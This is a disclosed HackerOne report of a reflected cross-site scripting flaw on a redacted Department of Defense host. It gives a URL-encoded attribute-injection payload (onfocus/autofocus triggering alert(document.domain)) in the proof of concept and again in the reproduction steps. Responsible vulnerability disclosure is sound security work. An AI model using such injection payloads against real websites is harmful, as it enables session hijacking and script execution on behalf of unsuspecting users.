---
title: "Reflected XSS at https://█████ via '██████████' parameter"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1457546"
url: https://hackerone.com/reports/1457546
severity: medium
state: closed
published: 2022-02-14
submitted: 2022-01-21
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS at https://█████ via "██████████" parameter

## Report Details
- **Report ID**: 1457546
- **URL**: https://hackerone.com/reports/1457546
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2022-01-21T16:38:51.751Z
- **Disclosed**: 2022-02-14T21:21:37.731Z

## Reporter
- **Username**: pelegn
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
There is Reflected Cross site scripting issue at the following url:

https://█████

Proof Of Concept

https://████████?█████=%22onfocus%3d%22alert(document.domain)%22autofocus%3d%22&█████████████████████=Search

████

Best Regards
@pelegn

## Impact

Cookies Exfiltration
SOAP Bypass
CORS Bypass
Executing javascript on the victim behalf

## System Host(s)
████████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
Navigate to https://████?███████=%22onfocus%3d%22alert(document.domain)%22autofocus%3d%22&█████████████████=Search

## Suggested Mitigation/Remediation Actions




## Attachments
No attachments
